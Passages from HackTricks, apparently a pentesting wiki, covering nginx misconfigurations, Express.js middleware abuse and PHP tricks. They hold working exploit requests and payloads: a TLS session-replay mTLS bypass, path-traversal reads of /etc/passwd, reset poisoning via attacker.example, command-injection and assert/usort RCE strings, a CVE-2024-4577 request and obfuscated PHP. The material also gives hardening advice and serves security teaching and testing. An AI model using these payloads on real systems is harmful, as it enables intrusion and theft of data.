If vulnerable, `X-Backup-Security` contains `base64(key):base64(iv)`. Decode both values and confirm the expected lengths (**32-byte key**, **16-byte IV**):

```bash
KEY_B64='<base64-key>'; IV_B64='<base64-iv>' KEY_HEX=$(printf '%s' "$KEY_B64" | base64 -d | xxd -p -c 0) IV_HEX=$(printf '%s' "$IV_B64" | base64 -d | xxd -p -c 0) unzip backup.zip -d backup openssl enc -aes-256-cbc -d -in backup/hash_info.txt -out hash_info.txt -K "$KEY_HEX" -iv "$IV_HEX" openssl enc -aes-256-cbc -d -in backup/nginx.zip -out nginx_dec.zip -K "$KEY_HEX" -iv "$IV_HEX" openssl enc -aes-256-cbc -d -in backup/nginx-ui.zip -out nginx-ui_dec.zip -K "$KEY_HEX" -iv "$IV_HEX"
```

After decryption, inspect the recovered nginx configs and the Nginx UI application data. A common post-exploitation path is: - Extract reverse-proxy and vhost details from `nginx_dec.zip` - Inspect `nginx-ui_dec.zip` for `app.ini`, `database.db`, API tokens, or certificate …

> Source: HackTricks

---

## Fast version fingerprinting from SPA assets

If the login page is a JS-heavy SPA, pull the main bundle from `/` and look for a dedicated version chunk:

```bash
curl -s http://admin.example/ | grep -oP 'assets/index-[^"]+\.js' curl -s http://admin.example/assets/index-<hash>.js | grep -oP 'version[-\\w]*\\.js' curl -s http://admin.example/assets/version-<hash>.js
```

On vulnerable Nginx UI builds this often returns a literal such as `const t="2.3.2"`, which is enough to match the vulnerable range before authenticating.

> Source: HackTricks

---

## Optional `mp4` module attack surface

The `ngx_http_mp4_module` remains worth checking during nginx assessments because it is **not built by default**, but when it is enabled and a location uses the `mp4;` directive, a hostile MP4 can still become a worker-crash primitive. The 2024 advisory (CVE-2024-7347) showed that simply **requesting a specially crafted MP4 through nginx pseudo-streaming** was enough to crash a worker; later 2026 advisories show the same module is still a recurring source of parser bugs. From an offensive perspective, this matters whenever an attacker can: - upload or replace media files later served through nginx - force nginx to parse attacker-controlled MP4 files from shared storage / object stores - hit video endpoints that rely on nginx pseudo-streaming instead of passing the file straight through Quick triage on a box or container:

```bash
nginx -V 2>&1 | grep -o -- '--with-http_mp4_module' rg -n '^\s*mp4\s*;' /etc/nginx /usr/local/nginx/conf 2>/dev/null
```

If both checks hit, test every upload-to-stream path as a potential nginx crash surface, not just as an application-level media parser bug.

> Source: HackTricks

---

## Raw backend response reading

Nginx offers a feature through `proxy_pass` that allows for the interception of errors and HTTP headers produced by the backend, aiming to hide internal error messages and headers. This is accomplished by Nginx serving custom error pages in response to backend errors. However, challenges arise when Nginx encounters an invalid HTTP request. Such a request gets forwarded to the backend as received, and the backend's raw response is then directly sent to the client without Nginx's intervention. Consider an example scenario involving a uWSGI application:

```python
def application(environ, start_response): start_response('500 Error', [('Content-Type', 'text/html'), ('Secret-Header', 'secret-info')]) return [b"Secret info, should not be visible!"]
```

To manage this, specific directives in the Nginx configuration are used:

```
http { error_page 500 /html/error.html; proxy_intercept_errors on; proxy_hide_header Secret-Header; }
```

- [**proxy_intercept_errors**](http://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_intercept_errors): This directive enables Nginx to serve a custom response for backend responses with a status code greater than 300. It ensures that, for our example …

> Source: HackTricks

---

## [Nginxpwner](https://github.com/stark0de/nginxpwner)

Nginxpwner is a simple tool to look for common Nginx misconfigurations and vulnerabilities.

> Source: HackTricks

---

## [gixy-ng](https://github.com/dvershinin/gixy) & [Gixy-Next](https://gixy.io/) & [GIXY](https://github.com/yandex/gixy)

- [Gixy-Next](https://gixy.io/) (an updated fork of GIXY) is a tool to analyze Nginx configurations, with the goal of finding vulnerabilities, insecure directives, and risky misconfigurations. It also finds misconfigurations affecting performance, and detects missed hardening opportunities, allowing automated flaw detection. - [gixy-ng](https://github.com/dvershinin/gixy) (the actively maintained fork of GIXY) is a tool to analyze Nginx configurations, with the goal of finding vulnerabilities, insecure directives, and risky misconfigurations. It also finds misconfigurations affecting performance, and detects missed hardening opportunities, allowing automated flaw detection.

> Source: HackTricks

---

## TLS session resumption bypass of client cert auth (CVE-2025-23419)

A February 2025 advisory disclosed that nginx 1.11.4–1.27.3 built with OpenSSL allows **reusing a TLS 1.3 session** from one name-based virtual host inside another, so a client that negotiated a certificate-free host can replay the ticket/PSK to jump into a vhost protected with `ssl_verify_client on;` and skip mTLS entirely. The bug triggers whenever multiple virtual hosts share the same TLS 1.3 session cache and tickets (see the 2025 nginx advisory referenced below). **Attacker playbook**

```bash
# 1. Create a TLS session on the public vhost and save the session ticket openssl s_client -connect public.example.com:443 -sess_out ticket.pem # 2. Replay that session ticket against the mTLS vhost before it expires openssl s_client -connect admin.example.com:443 -sess_in ticket.pem -ign_eof
```

If the target is vulnerable, the second handshake completes without presenting a client certificate, revealing protected locations. **What to audit** - Mixed `server_name` blocks that share `ssl_session_cache shared:SSL` plus `ssl_session_tickets on;`. - Admin/API blocks that expect mTLS but inherit shared session cache/ticket settings from public hosts. - Automation that enables TLS 1.3 session …

> Source: HackTricks

---

## Try it yourself

Detectify has created a GitHub repository where you can use Docker to set up your own vulnerable Nginx test server with some of the misconfigurations discussed in this article and try finding them yourself! [https://github.com/detectify/vulnerable-nginx](https://github.com/detectify/vulnerable-nginx)

> Source: HackTricks

---

## Unsafe path restriction <a href="#unsafe-variable-use" id="unsafe-variable-use"></a>

Check the following page to learn how to bypass directives like:

```plaintext
location = /admin { deny all; } location = /admin/ { deny all; }
```

> Source: HackTricks

---

## Unsafe variable use / HTTP Request Splitting <a href="#unsafe-variable-use" id="unsafe-variable-use"></a>

> [!CAUTION] > Variables containing a normalized URI, such as `$uri` and `$document_uri`, become dangerous when inserted into response headers or reconstructed upstream requests. `$request_uri` preserves the original request URI, but it is not a universal drop-in fix: validate the destination context and reject CR/LF or ambiguous path encodings. > > A regex can also be vulnerable like: > > `location ~ /docs/([^/])? { … $1 … }` - Vulnerable > > `location ~ /docs/([^/\s])? { … $1 … }` - Not vulnerable (checking spaces) > > `location ~ /docs/(.*)? { … $1 … }` - Not vulnerable A vulnerability in Nginx configuration is demonstrated by the example below: ``` location / { return 302 https://example.com$uri; } ``` The characters \r (Carriage Return) and \n (Line Feed) signify new line characters in HTTP requests, and their URL-encoded forms are represented as `%0d%0a`. Including these characters in a request (e.g., `http://localhost/%0d%0aDetectify:%20clrf`) to a misconfigured server results in the server issuing a new header named `Detectify`. This happens because the $uri variable decodes the URL-encoded new line characters, leading to an unexpected header in the response: ``` HTTP/1.1 …
```

> Source: HackTricks

---

## Any variable

It was discovered that **user-supplied data** might be treated as an **Nginx variable** under certain circumstances. The cause of this behavior remains somewhat elusive, yet it's not rare nor straightforward to verify. This anomaly was highlighted in a security report on HackerOne, which can be viewed [here](https://hackerone.com/reports/370094). Further investigation into the error message led to the identification of its occurrence within the [SSI filter module of Nginx's codebase](https://github.com/nginx/nginx/blob/2187586207e1465d289ae64cedc829719a048a39/src/http/modules/ngx_http_ssi_filter_module.c#L365), pinpointing Server Side Includes (SSI) as the root cause. To **detect this misconfiguration**, the following command can be executed, which involves setting a referer header to test for variable printing:

```bash
$ curl -H ‘Referer: bar’ http://localhost/foo$http_referer | grep ‘foobar’
```

Scans for this misconfiguration across systems revealed multiple instances where Nginx variables could be printed by a user. However, a decrease in the number of vulnerable instances suggests that efforts to patch this issue have been somewhat successful.

> Source: HackTricks

---

## Using try_files with $URI$ARGS variables

The following Nginx misconfiguration can lead to LFI: ``` location / { try_files $uri$args $uri$args/ /index.html; } ``` The `try_files` directive checks for files in the specified order and serves the first match. Its basic syntax is: ``` try_files file1 file2 ... fileN fallback; ``` Nginx will check for the existence of each file in the specified order. If a file exists, it will be served immediately. If none of the specified files exist, the request will be passed to the fallback option, which can be another URI or a specific error page. When `$uri$args` is used as a filesystem candidate, Nginx concatenates the normalized URI and raw query arguments into the path it tests. This unsafe mixing can make traversal content from the query string part of the filename. Consider this exploitable configuration: ``` http { server { root /var/www/html/public; location / { try_files $uri$args $uri$args/ /index.html; } } } ``` With following payload: ``` GET /?../../../../../../../../etc/passwd HTTP/1.1 Host: example.com ``` The payload escapes the configured root directory and loads `/etc/passwd`. Debug logs show the paths Nginx tests: ``` ...SNIP... 2025/07/11 15:49:16 [debug] 79694#79694: …
```

> Source: HackTricks

---

## `proxy_pass` path normalization & encoded slash confusion

A less obvious but very common reverse-proxy bug appears when a **prefix location** is combined with a `proxy_pass` that also contains a **URI path**. According to the [official `proxy_pass` docs](https://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_pass), if a URI is present in `proxy_pass`, nginx forwards the **normalized** request URI to the backend. That means **percent-decoding** and **dot-segment normalization** happen before the upstream sees the path. Example of risky configuration:

```nginx
location /api/ { proxy_pass http://backend/; }
```

With this configuration, a request such as `GET /api/public%2F%2E%2E%2Fsecret HTTP/1.1` is normalized by nginx to `/api/secret`, the `/api/` prefix is stripped, and the backend receives `/secret`. This creates several practical attack paths: - **Backend ACL bypasses** when nginx exposes only `/api/public/*` but the application also serves sensitive routes behind the same upstream - **Cache/key confusion** when the frontend and backend disagree on what resource was actually requested - **Breaking client-side mitigations** that relied on the browser keeping `%2F` encoded

> Source: HackTricks

---

## **DNS Spoofing Vulnerability**

DNS spoofing against Nginx is feasible under certain conditions. If an attacker knows the **DNS server** used by Nginx and can intercept its DNS queries, they can spoof DNS records. This method, however, is ineffective if Nginx is configured to use **localhost (127.0.0.1)** for DNS resolution. Nginx allows specifying a DNS server as follows:

```yaml
resolver 8.8.8.8;
```

> Source: HackTricks

---

## **Default Value in Map Directive**

In the **Nginx configuration**, the `map` directive often plays a role in **authorization control**. A common mistake is not specifying a **default** value, which could lead to unauthorized access. For instance:

```yaml
http { map $uri $mappocallow { /map-poc/private 0; /map-poc/secret 0; /map-poc/public 1; } }
```

```yaml
server { location /map-poc { if ($mappocallow = 0) {return 403;} return 200 "Hello. It is private area: $mappocallow"; } }
```

Without a `default`, a **malicious user** can bypass security by accessing an **undefined URI** within `/map-poc`. [The Nginx manual](https://nginx.org/en/docs/http/ngx_http_map_module.html) advises setting a **default value** to avoid such issues.

> Source: HackTricks

---

## **Malicious Response Headers**

As shown in [**this writeup**](https://mizu.re/post/cors-playground), certain upstream response headers change Nginx proxy behavior. They are listed in the [X-Accel documentation](https://www.nginx.com/resources/wiki/start/topics/examples/x-accel/). - `X-Accel-Redirect`: Instructs Nginx to internally redirect a request to a specified location. - `X-Accel-Buffering`: Controls whether Nginx should buffer the response or not. - `X-Accel-Charset`: Sets the character set for the response when using X-Accel-Redirect. - `X-Accel-Expires`: Sets the expiration time for the response when using X-Accel-Redirect. - `X-Accel-Limit-Rate`: Limits the rate of transfer for responses when using X-Accel-Redirect. For example, the header **`X-Accel-Redirect`** will cause an internal **redirect** in the nginx. So having an nginx configuration with something such as **`root /`** and a response from the web server with **`X-Accel-Redirect: .env`** will make nginx sends the content of **`/.env`** (Path Traversal).

> Source: HackTricks

---

## **`proxy_pass` and `internal` Directives**

The **`proxy_pass`** directive is utilized for redirecting requests to other servers, either internally or externally. The **`internal`** directive ensures that certain locations are only accessible within Nginx. While these directives are not vulnerabilities by themselves, their configuration requires careful examination to prevent security lapses.

> Source: HackTricks

---

## Black-box probes

```bash
# Compare a legitimate public path with an encoded traversal variant curl -i https://target.tld/api/public/info curl -i https://target.tld/api/public%2F%2E%2E%2Fsecret # If the backend reflects the route, look for normalization side effects curl -i https://target.tld/api/foo%2F%2E%2E%2F
```

If the second request suddenly returns a different upstream route, a login page, an admin-only response, or a cacheable private object, suspect `proxy_pass` normalization issues.

> Source: HackTricks

---

## Safer patterns

If nginx only needs to forward the request, prefer omitting the URI part:

```nginx
location /api/ { proxy_pass http://backend; }
```

If the path must be rewritten before proxying, explicitly define which canonical form is authorized and forwarded. `$request_uri` preserves the original path and arguments, whereas rewrite processing uses normalized URI state; forwarding the raw value can itself be unsafe unless encoded separators and dot segments are rejected.

> Source: HackTricks

---

## What to look for

From a config review perspective, prioritize blocks like:

```nginx
location /prefix/ { proxy_pass http://upstream/; } location /prefix/ { proxy_pass http://upstream/app/; }
```

These deserve extra attention if the upstream exposes both public and internal routes, or if nginx is used to enforce path-based authorization. This is closely related to the path-confusion ACL bypasses explained [in this page](../../pentesting-web/proxy-waf-protections-bypass.md).

> Source: HackTricks

---

## merge_slashes set to off

By default, Nginx's **`merge_slashes` directive** is set to **`on`**, which compresses multiple forward slashes in a URL into a single slash. This feature, while streamlining URL processing, can inadvertently conceal vulnerabilities in applications behind Nginx, particularly those prone to local file inclusion (LFI) attacks. Security experts **Danny Robinson and Rotem Bar** have highlighted the potential risks associated with this default behavior, especially when Nginx acts as a reverse-proxy. Do not treat `merge_slashes off` as a security fix. Disabling normalization may be useful during testing or required by an application, but it can expose backend traversal behavior that the default setting happened to mask. Align proxy and backend canonicalization, reject ambiguous paths, and enforce authorization on the canonical route. For more information check [Danny Robinson and Rotem Bar](https://medium.com/appsflyer/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d).

> Source: HackTricks

---

## proxy_set_header Upgrade & Connection

If the nginx server is configured to pass the Upgrade and Connection headers an [**h2c Smuggling attack**](../../pentesting-web/h2c-smuggling.md) could be performed to access protected/internal endpoints. > [!CAUTION] > This vulnerability can let an attacker **establish a tunnel to the `proxy_pass` endpoint** (`http://backend:9999` in this case), bypassing Nginx's normal per-request path checks. Example of vulnerable configuration to steal `/flag` from [here](https://bishopfox.com/blog/h2c-smuggling-request):

```
server { listen 443 ssl; server_name localhost; ssl_certificate /usr/local/nginx/conf/cert.pem; ssl_certificate_key /usr/local/nginx/conf/privkey.pem; location / { proxy_pass http://backend:9999; proxy_http_version 1.1; proxy_set_header Upgrade $http_upgrade; proxy_set_header Connection $http_connection; } location /flag { deny all; }
```

> [!WARNING] > Even if `proxy_pass` points to a specific **path**, such as `http://backend:9999/socket.io`, the upgraded connection is established with `http://backend:9999`. The tunneled protocol can therefore reach other paths on that internal endpoint; the path in `proxy_pass` does not constrain subsequent tunneled requests.

> Source: HackTricks

---

## Cookie Signature

The `cookie-monster` tool automates testing candidate Express.js cookie secrets and re-signing cookie values once a secret is known. Express commonly exposes two useful cookie formats: - `s:<value>.<sig>` signed cookies handled by `cookie-parser` or `express-session` - `j:<json>` JSON cookies that are automatically parsed by `cookie-parser` If `cookie-parser` receives a signed cookie and its signature is invalid, the unsigned value becomes `false` rather than the attacker-supplied string. When the application supplies an array of secrets, verification tries each secret in order, so retained rotation keys continue to validate old signatures.

> Source: HackTricks

---

## Encode and sign a new cookie

If you know the secret you can sign the cookie.

```bash
cookie-monster -e -f new_cookie.json -k secret
```

> Source: HackTricks

---

## Method Override Tunneling

Some Express apps use `method-override` to tunnel verbs that HTML forms cannot send natively. When enabled, always test whether you can smuggle dangerous methods through a route that the front-end, WAF, or CSRF logic assumed was only `POST`. Typical probes:

```http
POST /users/42 HTTP/1.1 Host: target.example X-HTTP-Method-Override: DELETE Content-Type: application/x-www-form-urlencoded confirm=yes
```

```http
POST /users/42?_method=PUT HTTP/1.1 Host: target.example Content-Type: application/x-www-form-urlencoded role=admin
```

Interesting impacts: - Reaching hidden `PUT` / `PATCH` / `DELETE` routes through a `POST`-only edge control - Bypassing route-specific middleware that only checks `req.method` - Triggering state-changing handlers via CSRF when the application validates only the outer request method The official `method-override` middleware checks only original `POST` requests by default (`options.methods: ['POST']`), so prioritize `POST` requests with header, body, and query-string override values.

> Source: HackTricks

---

## Query String and URL-Encoded Parser Abuse

Express targets often become interesting when they parse attacker-controlled keys into nested objects. - `req.query` can be configured with different parsers, including `qs` - `express.urlencoded({ extended: true })` uses `qs`-style parsing for `application/x-www-form-urlencoded` - Nested parsing unlocks object injection, mass assignment, NoSQL injection, and prototype pollution chains if the parsed object is merged into application state Practical payloads to try:

```bash
# Mass assignment style probe curl 'https://target.example/profile?role=admin&isAdmin=true' # Nested object / qs syntax curl 'https://target.example/search?user[role]=admin&filters[name][$ne]=x' # URL-encoded body against express.urlencoded({ extended: true }) curl -X POST 'https://target.example/api/update' -H 'Content-Type: application/x-www-form-urlencoded' --data 'profile[role]=admin&filters[$ne]=x'
```

If the app reflects or persists the resulting object, pivot into the dedicated pages for exploitation details: Extra tests that are worth sending against Express specifically:f}} Extra tests that are worth sending against Express specifically: - Deep nesting to look for parser limits, timeouts, or 400/413 …

> Source: HackTricks

---

## Quick Fingerprinting

Useful Express indicators during recon: - `X-Powered-By: Express` or stack traces mentioning `express`, `body-parser`, `qs`, `cookie-parser`, `express-session`, or `finalhandler` - Cookies prefixed with `s:` (signed cookie) or `j:` (JSON cookie) - Session cookies such as `connect.sid` - Hidden form fields or query parameters such as `_method=PUT` / `_method=DELETE` - Error pages leaking `Cannot GET /path`, `Cannot POST /path`, `Unexpected token` in `body-parser`, or `URIError` during query parsing When you confirm Express, focus on the middleware chain, because most interesting bugs come from parsers, proxy trust, session handling, and method-tunneling rather than from the framework core itself.

> Source: HackTricks

---

## `trust proxy` Abuse

If the app uses `app.set("trust proxy", true)` or trusts too many hops, Express will derive security-relevant values from forwarding headers. If the reverse proxy does not overwrite them, a client can spoof them directly. That affects: - `req.hostname` via `X-Forwarded-Host` - `req.protocol` via `X-Forwarded-Proto` - `req.ip` / `req.ips` via `X-Forwarded-For` This is useful for: - Password reset poisoning and absolute URL poisoning - Bypassing IP-based allowlists, rate limits, or audit trails - Influencing `secure` cookie handling and HTTPS-only logic in apps that key off `req.protocol` - Poisoning redirects or cacheable responses when the app templates absolute links with forwarded host/proto headers

```http
POST /reset-password HTTP/1.1 Host: target.example X-Forwarded-Host: attacker.example X-Forwarded-Proto: https X-Forwarded-For: 127.0.0.1 Content-Type: application/json {"email":"victim@target.example"}
```

Check whether generated links, redirect locations, logs, or access-control decisions now use attacker-supplied values. Related pages:

> Source: HackTricks

---

## Perl backticks/qx// sinks in Apache mod_perl handlers (reachability and exploitation)

One real-world pattern is Perl code building a shell command and executing it with backticks (`qx//`). In a `mod_perl` access handler, request data such as `$r->uri()` can reach that string before authentication completes. RCE requires both reachable attacker input and shell interpretation; neither `mod_perl` nor URI access alone creates command injection. Risky Perl execution primitives include: - Backticks / `qx//`: ``my $out = `cmd ...`;``. - One-argument `system STRING` when the string contains shell metacharacters; list form (`system PROGRAM, LIST`) avoids shell parsing. - Two-argument `open` with a pipe expression, such as `open my $fh, "cmd |"` or `"| cmd"`. Prefer three-argument `open` and explicit argument lists. - `IPC::Open3` with one command scalar can inherit Perl's single-string shell handling. Pass the program and arguments as separate list elements when no shell is required. - An explicit shell such as `system('/bin/sh', '-c', $attacker_string)`, which is dangerous even though it uses list form. Minimal vulnerable shape observed in the wild: ```perl sub getCASURL { ... my $exec_cmd = "..."; if ($type eq 'login') { $exec_cmd .= $uri; # $uri from $r->uri() → …
```

> Source: HackTricks

---

## Hardening

- Do not build shell strings. Prefer argument-vector execution: `system('/usr/bin/curl', '--silent', '--', $safe_url)`. - If a shell is unavoidable, escape strictly and consistently across all branches; treat $r->uri() as hostile. Consider URI::Escape for paths/queries and strong allowlists. - Avoid backticks/qx// for command execution; capture output via open3/list form if truly needed without invoking a shell. - In mod_perl handlers, keep auth/redirect code paths free of command execution or ensure identical sanitization across branches to avoid “fixed everywhere but one branch” regressions.

> Source: HackTricks

---

## Payload notes

- Try separators such as `;`, `&&`, `|`, backticks, `$()`, and encoded newlines (`%0A`) according to the surrounding quote context. - If other arguments are quoted but the URI remains raw in one branch, an end-of-string payload such as `;id#` or `&&/usr/bin/id#` may terminate the intended command and comment the remainder.

> Source: HackTricks

---

## Vulnerability hunting

- Patch-diff modules that assemble shell commands; look for inconsistent quoting between branches (e.g., if ($type eq 'login') left unescaped). - Grep for backticks, qx//, open\s*\(|\||, and system\s*\(\s*" to find string-based shells. Build a call graph from sink to request entry ($r) to verify pre-auth reachability. Real-world case: Dell UnityVSA pre-auth RCE (CVE-2025-36604) - Pre-auth command injection via backticks in AccessTool.pm:getCASURL when type == "login" concatenated raw $uri ($r->uri()). - Reachable through MOD_SEC_EMC::AccessHandler → make_return_address($r) → getCASLoginURL(..., type="login") → getCASURL(..., $uri, 'login'). - Practical nuance: use a resolvable path covered by the handler; otherwise the module won’t execute and the sink won’t be hit.

> Source: HackTricks

---

## **in_array()**

**Type juggling** also affects `in_array()` by default. Set the third argument to `true` to require strict comparison. As with `==`, the exact result of mixed string/number cases depends on the PHP version:

```php
$values = array("apple","orange","pear","grape"); var_dump(in_array(0, $values)); //True var_dump(in_array(0, $values, true)); //False
```

> Source: HackTricks

---

## Loose comparisons/Type Juggling ( == )

PHP's `==` operator performs type coercion and can produce surprising results. Use `===` when both value and type must match. Exact loose-comparison behavior is version-dependent: PHP 8 changed number-to-non-numeric-string comparisons, so many classic PHP 7 examples no longer evaluate to `true`. PHP comparison tables: [https://www.php.net/manual/en/types.comparisons.php](https://www.php.net/manual/en/types.comparisons.php) .png>) EN-PHP-loose-comparison-Type-Juggling-OWASP (1).pdf Classic cases to test include: - `"string" == 0` is `true` through PHP 7 but `false` in PHP 8 because the string is non-numeric. - Numeric strings can be converted for numeric comparison. Hex-string handling changed across older PHP releases, so verify examples such as `"0xAAAA" == "43690"` against the target version. - Strings matching numeric scientific notation, such as `"0e3264578"`, are numeric zero. A hash consisting of `0e` followed only by digits can therefore compare equal to another numeric-zero string under `==`. Precomputed examples are available at [spaze/hashes](https://github.com/spaze/hashes). - Other classic non-numeric-string-to-zero cases, such as `"X" == 0`, apply to PHP 7 and …

> Source: HackTricks

---

## Strict type Juggling

Even if `===` is **being used** there could be errors that makes the **comparison vulnerable** to **type juggling**. For example, if the comparison is **converting the data to a different type of object before comparing**:

```php
(int) "1abc" === (int) "1xyz" //This will be true
```

> Source: HackTricks

---

## Type Juggling for PHP obfuscation

```php
$obfs = "1"; //string "1" $obfs++; //int 2 $obfs += 0.2; //float 2.2 $obfs = 1 + "7 IGNORE"; //int 8 $obfs = "string" + array("1.1 striiing")[0]; //float 1.1 $obfs = 3+2 * (TRUE + TRUE); //int 7 $obfs .= ""; //string "7" $obfs += ""; //int 7
```

> Source: HackTricks

---

## preg_match(/^.\*/)

Applications sometimes use **`preg_match()`** to reject input matching a blacklist. This is fragile because regex semantics and error returns can be mishandled.

> Source: HackTricks

---

## **Length error bypass**

(This bypass was tried apparently on PHP 5.2.5 and I couldn't make it work on PHP 7.3.15)\ Some older configurations can make `preg_match()` fail on a very **large input** after reaching PCRE resource limits. This only becomes a bypass if the application treats the `false` error return as equivalent to the integer `0` “no match” result. For example, when blacklisting JSON, test:

```bash
payload = '{"cmd": "ls -la", "injected": "'+ "a"*1000001 + '"}'
```

From: [https://medium.com/bugbountywriteup/solving-each-and-every-fb-ctf-challenge-part-1-4bce03e2ecb0](https://medium.com/bugbountywriteup/solving-each-and-every-fb-ctf-challenge-part-1-4bce03e2ecb0)

> Source: HackTricks

---

## New line bypass

Without the `s` modifier, dot (`.`) does not match a newline. Consequently, a pattern anchored with `^` and built around `.*` may inspect only the first line even though `preg_match()` is processing the complete subject. Multiline input can then bypass the intended blacklist. For example:

```php
$myinput="aaaaaaa 11111111"; //Notice the new line echo preg_match("/1/",$myinput); //1 --> In this scenario preg_match find the char "1" echo preg_match("/1.*$/",$myinput); //1 --> In this scenario preg_match find the char "1" echo preg_match("/^.*1/",$myinput); //0 --> In this scenario preg_match DOESN'T find the char "1" echo preg_match("/^.*1.*$/",$myinput); //0 --> In this scenario preg_match DOESN'T find the char "1"
```

To bypass this check you could **send the value with new-lines urlencoded** (`%0A`) or if you can send **JSON data**, send it in **several lines**:

```php
{ "cmd": "cat /etc/passwd" }
```

Find an example here: [https://ramadistra.dev/fbctf-2019-rceservice](https://ramadistra.dev/fbctf-2019-rceservice)

> Source: HackTricks

---

## ReDoS Bypass

Trick from: [https://simones-organization-4.gitbook.io/hackbook-of-a-hacker/ctf-writeups/intigriti-challenges/1223](https://simones-organization-4.gitbook.io/hackbook-of-a-hacker/ctf-writeups/intigriti-challenges/1223) and [https://mizu.re/post/pong](https://mizu.re/post/pong) <figure><img src="../../../images/image (26).png" alt=""><figcaption></figcaption></figure> In short the problem happens because the `preg_*` functions in PHP builds upon the [PCRE library](http://www.pcre.org/). In PCRE certain regular expressions are matched by using a lot of recursive calls, which uses up a lot of stack space. It is possible to set a limit on the amount of recursions allowed, but in PHP this limit [defaults to 100.000](http://php.net/manual/en/pcre.configuration.php#ini.pcre.recursion-limit) which is more than fits in the stack. [This Stackoverflow thread](http://stackoverflow.com/questions/7620910/regexp-in-preg-match-function-returning-browser-error) was also linked in the post where it is talked more in depth about this issue. Our task was now clear:\ **Send an input that would make the regex do 100_000+ recursions, causing SIGSEGV, making the `preg_match()` function return `false` …

> Source: HackTricks

---

## strcmp()/strcasecmp()

On older PHP versions, code that used `strcmp()` or `strcasecmp()` for authentication and failed to validate input types could sometimes be bypassed by submitting an array (`password[]=`): the function emitted a warning and returned `null`, which loose surrounding logic could mistake for equality. Modern PHP enforces the string parameters and throws `TypeError`, so test this as a legacy behavior and examine how the application handles the exception.

```php
if (!strcmp("real_pwd","real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; } // Real Password if (!strcmp(array(),"real_pwd")) { echo "Real Password"; } else { echo "No Real Password"; } // Real Password
```

The same legacy pattern applies to `strcasecmp()`.

> Source: HackTricks

---

## **RCE via .htaccess**

If you can upload an Apache **`.htaccess`** file into a directory where overrides are permitted, you may be able to remap an attacker-controlled extension to the PHP handler and execute uploaded code. Different .htaccess shells can be found [here](https://github.com/wireghoul/htshells)

> Source: HackTricks

---

## **RCE via Assert()**

Before PHP 8.0, `assert()` could evaluate a string as PHP code; that behavior was deprecated in PHP 7.2 and removed in PHP 8.0. The following technique therefore applies only to older runtimes where string assertions are enabled. Usually the user variable is inserted into the middle of an assertion string. For example:\ `assert("strpos($_GET['page']),'..') === false")` --> In this case to get **RCE** you could do:

```
?page=a','NeVeR') === false and system('ls') and strpos('a
```

You will need to **break** the code **syntax**, **add** your **payload**, and then **fix it again**. You can use **logic operations** such as "**and" or "%26%26" or "|"**. Note that "or", "||" doesn't work because if the first condition is true our payload won't get executed. The same way ";" doesn't work as our payload won't be executed. **Other option** is to add to the string the execution of the command: `'.highlight_file('.passwd').'` **Other option** (if you have the internal code) is to modify some variable to alter the execution: `$file = "hola"`

> Source: HackTricks

---

## **RCE via usort()**

This function sorts an array using a specified callback.\ To abuse this function:

```php
<?php usort(VALUE, "cmp"); #Being cmp a valid function ?> VALUE: );phpinfo();# <?php usort();phpinfo();#, "cmp"); #Being cmp a valid function ?>
```

```php
<?php function foo($x,$y){ usort(VALUE, "cmp"); }?> VALUE: );}[PHP CODE];# <?php function foo($x,$y){ usort();}phpinfo;#, "cmp"); }?>
```

You can also use **//** to comment the rest of the code. To discover the number of parenthesis that you need to close: - `?order=id;}//`: we get an error message (`Parse error: syntax error, unexpected ';'`). We are probably missing one or more brackets. - `?order=id);}//`: we get a **warning**. That seems about right. - `?order=id));}//`: we get an error message (`Parse error: syntax error, unexpected ')' i`). We probably have too many closing brackets.

> Source: HackTricks

---

## **RCE via** **preg_replace()**

```php
preg_replace(pattern,replace,base) preg_replace("/a/e","phpinfo()","whatever")
```

The pattern must match at least once to execute the replacement. The `/e` (`PREG_REPLACE_EVAL`) modifier was deprecated in PHP 5.5 and removed in PHP 7.0, so this is a PHP 5-era technique.

> Source: HackTricks

---

## XAMPP CGI RCE - CVE-2024-4577

In affected Windows CGI deployments, the web server parses an HTTP request and constructs arguments for `php-cgi.exe`. The vulnerable character conversion allows option injection, including these directives for loading PHP code from the request body:

```jsx
-d allow_url_include=1 -d auto_prepend_file=php://input
```

The exploit substitutes byte `0xAD` for `-` before later normalization. See the example from [**this post**](https://labs.watchtowr.com/no-way-php-strikes-again-cve-2024-4577/):

```jsx
POST /test.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1 Host: User-Agent: curl/8.3.0 Accept: */* Content-Length: 23 Content-Type: application/x-www-form-urlencoded Connection: keep-alive <?php phpinfo(); ?>
```

> Source: HackTricks

---

## Common cookie-session locations

This is also valid for phpMyAdmin cookies. Cookies:

```
PHPSESSID phpMyAdmin
```

Locations:

```
/var/lib/php/sessions /var/lib/php5/ /tmp/ Example: ../../../../../../tmp/sess_d1d531db62523df80e1153ada1d4b02e
```

> Source: HackTricks

---

## Execute After Redirect (EAR)

If PHP is redirecting to another page but no **`die`** or **`exit`** function is **called after the header `Location`** is set, the PHP continues executing and appending the data to the body:

```php
<?php // In this page the page will be read and the content appended to the body of // the redirect response $page = $_GET['page']; header('Location: /index.php?page=default.html'); readfile($page); ?>
```

> Source: HackTricks

---

## **XOR**

```php
$_=("%28"^"[").("%33"^"[").("%34"^"[").("%2c"^"[").("%04"^"[").("%28"^"[").("%34"^"[").("%2e"^"[").("%29"^"[").("%38"^"[").("%3e"^"["); #show_source $__=("%0f"^"!").("%2f"^"_").("%3e"^"_").("%2c"^"_").("%2c"^"_").("%28"^"_").("%3b"^"_"); #.passwd $___=$__; #Could be not needed inside eval $_($___); #If ¢___ not needed then $_($__), show_source(.passwd)
```

> Source: HackTricks

---

## Perl like

```php
